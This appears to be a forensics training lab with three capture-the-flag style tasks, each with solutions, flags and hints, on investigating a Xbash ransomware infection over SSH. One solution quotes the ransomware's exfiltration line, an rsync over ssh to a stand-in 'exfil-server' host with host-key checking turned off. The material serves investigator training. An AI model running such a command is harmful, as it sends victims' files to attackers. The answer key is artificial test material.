### INFO_LEVEL
The victim machine was attacked by the Xbash ransomware. The attackers encrypted some files and left a ransom note behind. Your task is to investigate the attack, understand the malware's behavior, and gather evidence for further analysis.

### ACCESS_LEVEL
You have SSH access to the victim machine with the following credentials:
- Username: cyrano
- Password: cyrano

### TRAINING_LEVEL
#### Task Description
The attackers left a ransom note behind. Read this note and identify the C2 server port number used by the ransomware.

#### Step-by-Step Solution
1. SSH into the victim machine:
   ```bash
   ssh cyrano@192.168.90.10
   ```
2. Navigate to the home directory of the user:
   ```bash
   cd /home/cyrano
   ```
3. Read the ransom note:
   ```bash
   cat RANSOM_NOTE.txt
   ```
4. Look for the line that mentions the C2 server port number. The relevant line is:
   ```
   1. Connect to: c2-server:4443
   ```
5. The C2 server port number is `4443`.

#### Hidden Flag
4443

#### Hints
1. The ransom note contains information about how to contact the attackers. Look for the port number mentioned in the note.
2. The port number is mentioned in the context of connecting to the C2 server. Search for the term "Connect to" in the ransom note.
3. The port number is a four-digit number. It is explicitly stated in the ransom note.

### TRAINING_LEVEL
#### Task Description
The attacker left the ransomware script describing different steps performed by the ransomware malware. Identify this script.

#### Step-by-Step Solution
1. SSH into the victim machine:
   ```bash
   ssh cyrano@192.168.90.10
   ```
2. Navigate to the `/tmp` directory:
   ```bash
   cd /tmp
   ```
3. List all files, including hidden ones:
   ```bash
   ls -la
   ```
4. Look for the ransomware script. The script is named `.crypt_agent`.

#### Hidden Flag
.crypt_agent

#### Hints
1. The ransomware script is likely to be in a common location for temporary files. Check the `/tmp` directory.
2. The script might be a hidden file. Use the `ls -la` command to list all files, including hidden ones.
3. The script name starts with a dot (.) and is related to cryptographic operations.

### TRAINING_LEVEL
#### Task Description
Analyze the ransomware script identified in the previous step to find the remote destination used to send files to the exfiltration server.

#### Step-by-Step Solution
1. SSH into the victim machine:
   ```bash
   ssh cyrano@192.168.90.10
   ```
2. Navigate to the `/tmp` directory:
   ```bash
   cd /tmp
   ```
3. Read the ransomware script:
   ```bash
   cat .crypt_agent
   ```
4. Look for the `_exfil` function in the script. The relevant line is:
   ```bash
   rsync -az --timeout=10 -e "ssh -o StrictHostKeyChecking=no" "${TARGET}/" exfil-server:/var/exfil/victim/ 2>/dev/null || true
   ```
5. The remote destination used to send files to the exfiltration server is `exfil-server:/var/exfil/victim/`.

#### Hidden Flag
exfil-server:/var/exfil/victim/

#### Hints
1. The remote destination is mentioned in the `_exfil` function of the ransomware script. Look for the `rsync` command.
2. The destination is specified as an argument to the `rsync` command. It includes the hostname and the path.
3. The destination path starts with `exfil-server:` and includes a directory path.